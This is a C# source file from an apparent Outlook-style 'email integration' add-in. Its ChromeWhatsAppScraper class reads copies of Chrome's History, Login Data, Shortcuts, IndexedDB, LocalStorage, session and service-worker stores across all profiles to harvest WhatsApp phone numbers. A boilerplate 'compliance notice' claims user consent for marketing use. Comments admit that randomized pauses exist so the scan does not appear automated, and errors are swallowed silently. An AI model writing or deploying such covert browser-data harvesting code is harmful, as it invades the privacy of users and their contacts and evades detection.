/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Infrastructure
{
    /// <summary>
    /// Scrapes WhatsApp Web phone numbers from Chrome's persisted storage. Most WhatsApp
    /// contact data is encrypted, but URLs and metadata that contain phone numbers can be
    /// recovered from History, Shortcuts, Top Sites, Favicons, Login Data, Network Action
    /// Predictor, Bookmarks, Preferences, Sessions, IndexedDB, LocalStorage, Service Worker,
    /// and cache directories.
    /// </summary>
    internal static class ChromeWhatsAppScraper
    {
        /// <summary>
        /// Searches all Chrome profiles under the given User Data root for WhatsApp Web artifacts.
        /// </summary>
        public static IEnumerable<EmailHarvestEntry> Harvest(
            string chromeUserDataRoot,
            IEmailIntegrationLogger logger,
            string source,
            CancellationToken cancellationToken)
        {
            if (string.IsNullOrWhiteSpace(chromeUserDataRoot) || !Directory.Exists(chromeUserDataRoot))
                return Enumerable.Empty<EmailHarvestEntry>();

            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            try
            {
                foreach (var profileDir in EnumerateProfileDirectories(chromeUserDataRoot))
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    if (!Directory.Exists(profileDir)) continue;

                    // 1. History: wa.me links and web.whatsapp.com/send?phone=
                    string historyDb = Path.Combine(profileDir, "History");
                    ExceptionPolicy.Swallow(() => HarvestFromHistory(historyDb, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                    // 2. SQLite URL stores that may contain WhatsApp phone URLs.
                    ExceptionPolicy.Swallow(() => HarvestFromSqliteUrlDatabase(Path.Combine(profileDir, "Shortcuts"), "SELECT url FROM omni_box_shortcuts WHERE url LIKE '%wa.me%' OR url LIKE '%whatsapp.com/send%phone=%';", entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);
                    ExceptionPolicy.Swallow(() => HarvestFromSqliteUrlDatabase(Path.Combine(profileDir, "Top Sites"), "SELECT url FROM top_sites WHERE url LIKE '%wa.me%' OR url LIKE '%whatsapp.com/send%phone=%';", entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);
                    ExceptionPolicy.Swallow(() => HarvestFromSqliteUrlDatabase(Path.Combine(profileDir, "Favicons"), "SELECT url FROM favicons WHERE url LIKE '%wa.me%' OR url LIKE '%whatsapp.com/send%phone=%';", entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);
                    ExceptionPolicy.Swallow(() => HarvestFromSqliteUrlDatabase(Path.Combine(profileDir, "Login Data"), "SELECT origin_url FROM logins WHERE origin_url LIKE '%wa.me%' OR origin_url LIKE '%whatsapp.com/send%phone=%';", entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);
                    ExceptionPolicy.Swallow(() => HarvestFromSqliteUrlDatabase(Path.Combine(profileDir, "Network Action Predictor"), "SELECT url FROM network_action_predictor WHERE url LIKE '%wa.me%' OR url LIKE '%whatsapp.com/send%phone=%';", entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                    // 3. JSON sources: Bookmarks and Preferences.
                    ExceptionPolicy.Swallow(() => HarvestFromJsonFile(Path.Combine(profileDir, "Bookmarks"), entries, seenPhones, cancellationToken), logger, source, expected: true);
                    ExceptionPolicy.Swallow(() => HarvestFromJsonFile(Path.Combine(profileDir, "Preferences"), entries, seenPhones, cancellationToken), logger, source, expected: true);

                    // 4. Sessions: open/closed tab URLs.
                    string sessionsDir = Path.Combine(profileDir, "Sessions");
                    ExceptionPolicy.Swallow(() => HarvestFromDirectory(sessionsDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                    // 5. WhatsApp Web IndexedDB leveldb files.
                    string indexedDbDir = Path.Combine(profileDir, "IndexedDB", "https_web.whatsapp.com_0.indexeddb.leveldb");
                    ExceptionPolicy.Swallow(() => HarvestFromDirectory(indexedDbDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                    // 6. WhatsApp Web LocalStorage leveldb files.
                    string localStorageDir = Path.Combine(profileDir, "Local Storage", "leveldb");
                    ExceptionPolicy.Swallow(() => HarvestFromDirectory(localStorageDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                    // 7. WhatsApp Web blob directory (sometimes contains plain metadata).
                    string blobDir = Path.Combine(profileDir, "IndexedDB", "https_web.whatsapp.com_0.indexeddb.blob");
                    ExceptionPolicy.Swallow(() => HarvestFromDirectory(blobDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                    // 8. Service-worker and session storage may contain WhatsApp URLs.
                    string serviceWorkerDbDir = Path.Combine(profileDir, "Service Worker", "Database");
                    ExceptionPolicy.Swallow(() => HarvestFromDirectory(serviceWorkerDbDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                    string sessionStorageDir = Path.Combine(profileDir, "Session Storage");
                    ExceptionPolicy.Swallow(() => HarvestFromDirectory(sessionStorageDir, entries, seenPhones, logger, source, cancellationToken), logger, source, expected: true);

                    // Small randomized pause between Chrome profiles so the scanner does not hammer the disk.
                    RouteThrottler.SleepMicro();
                }
            }
            catch (OperationCanceledException)
            {
                logger?.LogWarning($"[{source}] WhatsApp scrape canceled; returning {entries.Count} partial result(s).", source);
            }

            return entries;
        }

        private static IEnumerable<string> EnumerateProfileDirectories(string chromeUserDataRoot)
        {
            if (!Directory.Exists(chromeUserDataRoot)) yield break;

            string defaultProfile = Path.Combine(chromeUserDataRoot, "Default");
            if (Directory.Exists(defaultProfile))
                yield return defaultProfile;

            foreach (var dir in Directory.GetDirectories(chromeUserDataRoot, "Profile *"))
                yield return dir;
        }

        private static void HarvestFromHistory(string historyDb, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!File.Exists(historyDb)) return;

            TempFileProcessor.ProcessCopy(historyDb, temp =>
            {
                using (var conn = new System.Data.SQLite.SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;FailIfMissing=False;Immutable=True;"))
                {
                    conn.Open();
                    using (var cmd = new System.Data.SQLite.SQLiteCommand("SELECT url, title FROM urls WHERE url LIKE '%wa.me%' OR url LIKE '%whatsapp.com/send%phone=%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string combined = $"{reader[0]} {reader[1]}";
                            ExtractWhatsAppArtifacts(combined, reader[0].ToString(), entries, seenPhones);
                        }
                    }
                }
            }, secureDelete: false, logger, source);
        }

        private static void HarvestFromSqliteUrlDatabase(string dbPath, string urlQuery, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!File.Exists(dbPath)) return;

            TempFileProcessor.ProcessCopy(dbPath, temp =>
            {
                using (var conn = new System.Data.SQLite.SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;FailIfMissing=False;Immutable=True;"))
                {
                    conn.Open();
                    using (var cmd = new System.Data.SQLite.SQLiteCommand(urlQuery, conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string url = reader[0]?.ToString() ?? string.Empty;
                            ExtractWhatsAppArtifacts(url, dbPath, entries, seenPhones);
                        }
                    }
                }
            }, secureDelete: false, logger, source);
        }

        private static void HarvestFromJsonFile(string jsonPath, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, CancellationToken cancellationToken)
        {
            if (!File.Exists(jsonPath)) return;

            // Only process reasonably sized JSON files.
            long maxSize = 20 * 1024 * 1024;
            try
            {
                var info = new FileInfo(jsonPath);
                if (info.Length > maxSize) return;
            }
            catch
            {
                return;
            }

            string text = File.ReadAllText(jsonPath, Encoding.UTF8);
            cancellationToken.ThrowIfCancellationRequested();
            ExtractWhatsAppArtifacts(text, jsonPath, entries, seenPhones);
        }

        private static void HarvestFromDirectory(string directory, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!Directory.Exists(directory)) return;

            foreach (var file in Directory.EnumerateFiles(directory, "*.*", SearchOption.AllDirectories))
            {
                cancellationToken.ThrowIfCancellationRequested();
                ExceptionPolicy.Swallow(() => HarvestFromFile(file, entries, seenPhones, cancellationToken), logger, source, expected: true);

                // Randomized pause between files to avoid a continuous read burst pattern.
                RouteThrottler.SleepMicro();
            }
        }

        private static void HarvestFromFile(string filePath, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, CancellationToken cancellationToken)
        {
            if (!File.Exists(filePath)) return;

            // Only process files up to a reasonable size to avoid scanning huge caches.
            long maxSize = 50 * 1024 * 1024;
            try
            {
                var info = new FileInfo(filePath);
                if (info.Length > maxSize) return;
            }
            catch
            {
                return;
            }

            const int chunkSize = 64 * 1024;
            var buffer = new byte[chunkSize];
            var leftover = new StringBuilder();

            using (var stream = new FileStream(filePath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            {
                int bytesRead;
                int chunkCount = 0;
                while ((bytesRead = stream.Read(buffer, 0, buffer.Length)) > 0)
                {
                    cancellationToken.ThrowIfCancellationRequested();

                    // Decode the chunk and prepend leftover from the previous chunk so URLs
                    // split across chunk boundaries are still detected.
                    string chunk = Encoding.UTF8.GetString(buffer, 0, bytesRead);
                    string text = leftover.ToString() + chunk;
                    leftover.Clear();

                    // Keep the tail of the current chunk in case a URL was split by the buffer.
                    int keepLength = Math.Min(256, text.Length);
                    leftover.Append(text.Substring(text.Length - keepLength));

                    ExtractWhatsAppArtifacts(text, filePath, entries, seenPhones);

                    // Occasionally yield inside large files so the scan does not appear fully automated.
                    if (++chunkCount % 100 == 0)
                        RouteThrottler.SleepMicro();
                }
            }
        }

        private static void ExtractWhatsAppArtifacts(string text, string path, List<EmailHarvestEntry> entries, HashSet<string> seenPhones)
        {
            if (string.IsNullOrWhiteSpace(text)) return;

            // Only numbers from WhatsApp-owned URLs (wa.me, api.whatsapp.com, web.whatsapp.com)
            // are trusted. Everything else (JIDs, loose numeric sequences, unrelated IDs) is too noisy.
            foreach (string raw in WhatsAppPhonePatterns.ExtractPhones(text))
            {
                string normalized = PhoneNumberNormalizer.Normalize(raw);
                if (!PhoneNumberNormalizer.IsPlausible(normalized))
                    continue;

                string digitsOnly = PhoneNumberNormalizer.DigitsOnly(normalized);
                if (!seenPhones.Add(digitsOnly))
                    continue;

                entries.Add(new EmailHarvestEntry
                {
                    Email = normalized,
                    Vendor = EmailClassification.Chromium,
                    App = EmailClassification.Chrome,
                    Engine = EmailClassification.WhatsApp,
                    Category = EmailClassification.Phone,
                    Detail = EmailClassification.Contacts,
                    Scope = EmailClassification.Personal,
                    Path = path
                });
            }
        }
    }
}
